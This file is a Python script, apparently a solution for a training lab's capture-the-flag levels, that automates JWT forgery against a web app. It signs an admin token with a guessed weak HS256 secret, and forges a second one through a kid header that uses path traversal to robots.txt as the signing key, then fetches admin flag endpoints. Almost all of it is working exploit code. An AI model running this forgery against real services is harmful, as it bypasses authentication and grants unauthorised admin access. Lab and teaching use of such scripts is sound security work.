#!/usr/bin/env python3
"""04 · JWT 伪造自动化：弱密钥 HS256 与 kid 路径穿越。

对应关卡：jwt-weak / jwt-kid
用法：python scripts/python/04_jwt_forge.py [--mode both|weak|kid]
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import time

from common import build_parser, new_session, normalize_base, require_flag


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def encode_segment(obj: dict) -> str:
    return b64url(json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))


def sign(header: dict, payload: dict, key: bytes) -> str:
    signing_input = f"{encode_segment(header)}.{encode_segment(payload)}"
    signature = hmac.new(key, signing_input.encode("ascii"), hashlib.sha256).digest()
    return f"{signing_input}.{b64url(signature)}"


def decode_json(segment: str) -> dict:
    padding = "=" * (-len(segment) % 4)
    return json.loads(base64.urlsafe_b64decode(segment + padding))


def main() -> None:
    parser = build_parser("BreachLab · JWT 伪造")
    parser.add_argument("--mode", choices=("both", "weak", "kid"), default="both")
    parser.add_argument("--weak-secret", default="starport2024", help="jwt-weak 关卡使用的弱密钥")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    session = new_session(args)

    def get_token(path: str) -> str:
        response = session.post(
            f"{base}{path}",
            json={"username": "lin.xiao", "password": "welcome123"},
            timeout=args.timeout,
        )
        if not response.ok:
            raise SystemExit(f"[-] 获取 JWT 失败：HTTP {response.status_code} {response.text[:160]}")
        token = response.json().get("token")
        if not token:
            raise SystemExit(f"[-] 响应中没有 token：{response.text[:160]}")
        header_b64, payload_b64, _ = token.split(".")
        print(f"[*] 原始 JWT header：{decode_json(header_b64)}")
        print(f"[*] 原始 JWT payload：{decode_json(payload_b64)}")
        return token

    now = int(time.time())
    admin_payload = {"sub": 1000, "username": "admin", "role": "admin", "scope": "api", "exp": now + 3600}

    if args.mode in ("both", "weak"):
        get_token("/api/jwt/login")
        forged = sign({"alg": "HS256", "typ": "JWT"}, admin_payload, args.weak_secret.encode("utf-8"))
        response = session.get(
            f"{base}/api/admin/jwt-flag",
            headers={"Authorization": f"Bearer {forged}"},
            timeout=args.timeout,
        )
        require_flag("jwt-weak", response.text)

    if args.mode in ("both", "kid"):
        get_token("/api/jwt-kid/login")
        robots = session.get(f"{base}/robots.txt", timeout=args.timeout).text
        print(f"[*] 使用 robots.txt 内容作为 kid 指向的签名密钥（长度 {len(robots)} 字节）")
        forged = sign(
            {"alg": "HS256", "typ": "JWT", "kid": "../public/robots.txt"},
            admin_payload,
            robots.encode("utf-8"),
        )
        response = session.get(
            f"{base}/api/admin/jwt-kid-flag",
            headers={"Authorization": f"Bearer {forged}"},
            timeout=args.timeout,
        )
        require_flag("jwt-kid", response.text)


if __name__ == "__main__":
    main()
